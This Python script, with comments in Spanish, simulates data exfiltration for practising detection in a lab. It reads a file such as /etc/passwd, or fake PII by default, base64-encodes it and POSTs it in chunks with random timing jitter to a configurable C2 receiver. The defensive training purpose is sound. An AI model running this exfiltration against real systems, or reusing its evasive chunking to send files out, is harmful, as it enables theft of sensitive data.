"""Simulación de exfiltración de datos hacia un servidor C2 falso.

Lee un archivo "sensible" y lo envía en chunks base64 con jitter temporal al
receptor (c2-receiver). Sirve para practicar detección de exfiltración:
egress filtering, DLP, alertas de volumen de salida anómalo.

Uso:
  python exfil_sim.py                                     # envía /etc/hostname + PII falsa
  python exfil_sim.py --c2 http://c2-receiver:9000/collect --file /etc/passwd --chunks 12
"""
import argparse
import base64
import json
import random
import sys
import time
import urllib.error
import urllib.request

FAKE_PII = "\n".join(
    f"{i},usuario{i}@empresa.com,4111-1111-1111-{i:04d},CURP{i:014d}" for i in range(1, 51)
)


def send_chunk(c2: str, seq: int, total: int, data: str) -> int:
    req = urllib.request.Request(
        c2,
        data=json.dumps({"seq": seq, "total": total, "data": data}).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=5) as resp:
            return resp.status
    except urllib.error.URLError:
        return -1


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--c2", default="http://c2-receiver:9000/collect", help="URL del receptor C2")
    parser.add_argument("--file", help="archivo a exfiltrar (por defecto: PII falsa generada)")
    parser.add_argument("--chunks", type=int, default=8, help="número de chunks")
    parser.add_argument("--jitter", type=float, default=1.0, help="jitter máximo entre envíos (s)")
    args = parser.parse_args()

    if args.file:
        try:
            with open(args.file, "rb") as fh:
                raw = fh.read()
        except OSError as exc:
            print(f"[!] no se pudo leer {args.file}: {exc}")
            return 1
        source = args.file
    else:
        raw = FAKE_PII.encode()
        source = "PII falsa generada"

    encoded = base64.b64encode(raw).decode()
    size = max(1, len(encoded) // args.chunks)
    chunks = [encoded[i : i + size] for i in range(0, len(encoded), size)]

    print(f"[*] Exfiltrando {len(raw)} bytes ({source}) en {len(chunks)} chunks hacia {args.c2}")
    for seq, chunk in enumerate(chunks, start=1):
        status = send_chunk(args.c2, seq, len(chunks), chunk)
        print(f"    chunk {seq}/{len(chunks)} ({len(chunk)} chars) -> HTTP {status}")
        time.sleep(random.uniform(0.1, args.jitter))

    print("[+] Exfiltración completada — revisa los logs del c2-receiver")
    return 0


if __name__ == "__main__":
    sys.exit(main())
